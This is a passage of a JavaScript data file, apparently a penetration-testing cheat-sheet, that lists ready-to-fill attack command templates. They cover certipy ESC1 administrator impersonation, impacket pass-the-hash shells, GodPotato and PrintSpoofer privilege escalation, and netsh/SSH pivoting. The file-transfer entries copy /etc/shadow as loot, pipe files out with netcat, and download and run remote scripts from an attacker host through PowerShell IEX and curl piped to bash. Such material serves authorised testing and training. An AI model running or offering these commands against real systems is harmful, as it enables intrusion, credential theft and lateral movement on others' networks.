    description: "Request a certificate as Administrator through an ESC1 template (one that lets you set the subject). Take the CA and template names from `certipy find`.",
    commandTemplate: "certipy req -u {USER}@{DOMAIN} -p \"{PASSWORD}\" -dc-ip {TARGET_IP} -ca {CA_NAME} -template {TEMPLATE} -upn administrator@{DOMAIN}",
    tags: ['certipy', 'esc1', 'impersonation', 'active-directory'],
    platform: 'Windows',
    runsOn: 'attacker'
  },
  {
    id: 'impacket-wmiexec-pth',
    title: 'Impacket WMIExec (Pass-The-Hash)',
    category: 'active-directory',
    description: 'Execute semi-interactive commands over WMI using NTLM hash without knowing plaintext password.',
    commandTemplate: 'impacket-wmiexec -hashes :{NTLM_HASH} {USER}@{TARGET_IP}',
    tags: ['impacket', 'wmiexec', 'pth', 'lateral-movement'],
    platform: 'Windows',
    runsOn: 'attacker'
  },
  {
    id: 'impacket-psexec-pth',
    title: 'Impacket PSExec (Pass-The-Hash as SYSTEM)',
    category: 'active-directory',
    description: 'Spawn SYSTEM service shell on target using NTLM hash over SMB port 445.',
    commandTemplate: 'impacket-psexec -hashes :{NTLM_HASH} Administrator@{TARGET_IP}',
    tags: ['impacket', 'psexec', 'pth', 'windows'],
    platform: 'Windows',
    runsOn: 'attacker'
  },
  {
    id: 'winpeas-powershell',
    title: 'WinPEAS In-Memory Download & Execute',
    category: 'active-directory',
    description: 'Execute WinPEAS privilege escalation scanner directly in memory via WebClient.',
    commandTemplate: 'powershell -ep bypass -c "IEX(New-Object Net.WebClient).DownloadString(\'http://{LHOST}:8000/winPEAS.ps1\')"',
    tags: ['winpeas', 'privesc', 'powershell', 'windows'],
    platform: 'Windows',
    runsOn: 'target'
  },
  {
    id: 'always-install-elevated',
    title: 'AlwaysInstallElevated Registry Query',
    category: 'active-directory',
    description: 'Verify if MSI packages run with elevated SYSTEM permissions via registry keys.',
    commandTemplate: 'reg query HKCU\\SOFTWARE\\Policies\\Microsoft\\Windows\\Installer /v AlwaysInstallElevated & reg query HKLM\\SOFTWARE\\Policies\\Microsoft\\Windows\\Installer /v AlwaysInstallElevated',
    tags: ['alwaysinstallelevated', 'msi', 'privesc', 'windows'],
    platform: 'Windows',
    runsOn: 'target'
  },
  {
    id: 'unquoted-service-paths',
    title: 'Unquoted Service Path Enumeration',
    category: 'active-directory',
    description: "Find auto-start services whose path has a space and no quotes. wmic is removed on recent Windows 11, so the PowerShell line is the fallback.",
    commandTemplate: "wmic service get name,pathname,startmode | findstr /i \"Auto\" | findstr /i /v \"C:\\Windows\\\\\" | findstr /i /v \"\"\"\n\n# PowerShell (works without wmic):\nGet-CimInstance Win32_Service | Where-Object { $_.StartMode -eq 'Auto' -and $_.PathName -notmatch '^\"' -and $_.PathName -match ' ' -and $_.PathName -notmatch '^C:\\\\Windows' } | Select-Object Name,PathName",
    tags: ['unquoted-service', 'wmic', 'privesc', 'windows'],
    platform: 'Windows',
    runsOn: 'target'
  },
  {
    id: 'godpotato-privesc',
    title: 'GodPotato SeImpersonatePrivilege Exploit',
    category: 'active-directory',
    description: 'Abuse SeImpersonatePrivilege on Windows Server 2012-2022 via DCOM/RPC reflection.',
    commandTemplate: 'GodPotato-NET4.exe -cmd "cmd.exe /c whoami"',
    tags: ['godpotato', 'seimpersonate', 'potato', 'privesc'],
    platform: 'Windows',
    runsOn: 'target'
  },
  {
    id: 'printspoofer-privesc',
    title: 'PrintSpoofer SeImpersonate / Named Pipe Exploit',
    category: 'active-directory',
    description: 'Elevate from service account to SYSTEM via print spooler named pipe reflection.',
    commandTemplate: 'PrintSpoofer64.exe -i -c cmd',
    tags: ['printspoofer', 'seimpersonate', 'named-pipe', 'privesc'],
    platform: 'Windows',
    runsOn: 'target'
  },

  // =================== ADDITIONAL PIVOTING & LATERAL MOVEMENT ===================
  {
    id: 'proxychains-nmap',
    title: 'Proxychains TCP Full Connect Nmap Scan',
    category: 'pivoting',
    description: "Scan an internal host through a SOCKS proxy (Chisel or ssh -D on 127.0.0.1:1080, set in /etc/proxychains4.conf as `socks5 127.0.0.1 1080` in place of the default socks4 9050 line). Only full TCP connect scans work through a proxy. Set Target IP to the internal host.",
    commandTemplate: "proxychains4 -q nmap -sT -Pn -n --top-ports 100 {TARGET_IP}",
    tags: ['proxychains', 'pivot', 'nmap', 'socks'],
    platform: 'Both',
    runsOn: 'attacker'
  },
  {
    id: 'netsh-portproxy',
    title: 'Netsh Native Windows Port Forwarding',
    category: 'pivoting',
    description: "Forward a port on a Windows pivot host to an internal machine with no extra tools. Needs an administrator shell. Set Target IP to the internal machine.",
    commandTemplate: "netsh interface portproxy add v4tov4 listenport=8080 listenaddress=0.0.0.0 connectport=80 connectaddress={TARGET_IP}\nnetsh advfirewall firewall add rule name=\"zb-8080\" dir=in action=allow protocol=TCP localport=8080\nnetsh interface portproxy show all\n\n# Remove when done:\nnetsh interface portproxy delete v4tov4 listenport=8080 listenaddress=0.0.0.0\nnetsh advfirewall firewall delete rule name=\"zb-8080\"",
    tags: ['netsh', 'portproxy', 'pivot', 'windows'],
    platform: 'Windows',
    runsOn: 'target'
  },
  {
    id: 'ssh-reverse-forward',
    title: "SSH Remote Port Forwarding (-R)",
    category: 'pivoting',
    description: "Run on the target to publish one of its local-only ports (here 80) on your machine at 127.0.0.1:9999. Needs an SSH server on your machine; use a throwaway user (replace kali) and stop it afterwards.",
    commandTemplate: "ssh -N -R 9999:127.0.0.1:80 kali@{LHOST}",
    tags: ['ssh', 'reverse-forward', 'tunnel', 'pivot'],
    platform: 'Both',
    runsOn: 'target'
  },

  // =================== ADDITIONAL FILE TRANSFERS ===================
  {
    id: 'base64-transfer-linux',
    title: 'Base64 Binary Pipe (Linux)',
    category: 'file-transfer',
    description: 'Encode binary file into single-line Base64 string for copy-pasting over low-priv shell.',
    commandTemplate: 'cat file.bin | base64 -w 0',
    tags: ['base64', 'transfer', 'linux'],
    platform: 'Linux'
  },
  {
    id: 'base64-decode-windows',
    title: 'Base64 Binary Reconstruct (Windows PowerShell)',
    category: 'file-transfer',
    description: 'Reconstruct Base64 string back into executable binary on target Windows machine.',
    commandTemplate: "[IO.File]::WriteAllBytes(\"C:\\Windows\\Temp\\tool.exe\", [Convert]::FromBase64String(\"BASE64_STRING\"))",
    tags: ['base64', 'powershell', 'transfer', 'windows'],
    platform: 'Windows',
    runsOn: 'target'
  },
  {
    id: 'smb-netuse',
    title: 'SMB Share Drive Mount & Copy (Windows)',
    category: 'file-transfer',
    description: 'Mount remote attacker SMB share as network drive letter and copy tools.',
    commandTemplate: "net use Z: \\\\{LHOST}\\share /user:zb zb && copy Z:\\tool.exe C:\\Windows\\Temp\\tool.exe",
    tags: ['smb', 'net-use', 'transfer', 'windows'],
    platform: 'Windows',
    runsOn: 'target'
  },
  {
    id: 'scp-download',
    title: 'SCP Secure File Download from Remote Target',
    category: 'file-transfer',
    description: 'Download looted databases or shadow files from compromised host over SSH.',
    commandTemplate: 'scp -P 22 {USER}@{TARGET_IP}:/etc/shadow ./loot_shadow.txt',
    tags: ['scp', 'ssh', 'loot', 'download'],
    platform: 'Both',
    runsOn: 'attacker'
  },
  {
    id: 'netcat-file-send',
    title: 'Netcat Raw TCP File Stream',
    category: 'file-transfer',
    description: 'Stream files or directory tarballs over raw TCP socket between hosts.',
    commandTemplate: '# On Receiver:\nnc -lvnp 9001 > loot.tar.gz\n\n# On Sender:\nnc {LHOST} 9001 < loot.tar.gz',
    tags: ['netcat', 'stream', 'transfer'],
    platform: 'Both'
  },
  {
    id: 'curl-bash-oneliner',
    title: 'cURL to Bash In-Memory Execution',
    category: 'file-transfer',
    description: 'Download and pipe shell scripts straight into memory without touching disk.',
    commandTemplate: 'curl -sSL http://{LHOST}:8000/script.sh | bash',
    tags: ['curl', 'bash', 'stager', 'in-memory'],
    platform: 'Linux',
    runsOn: 'target'
  }
];
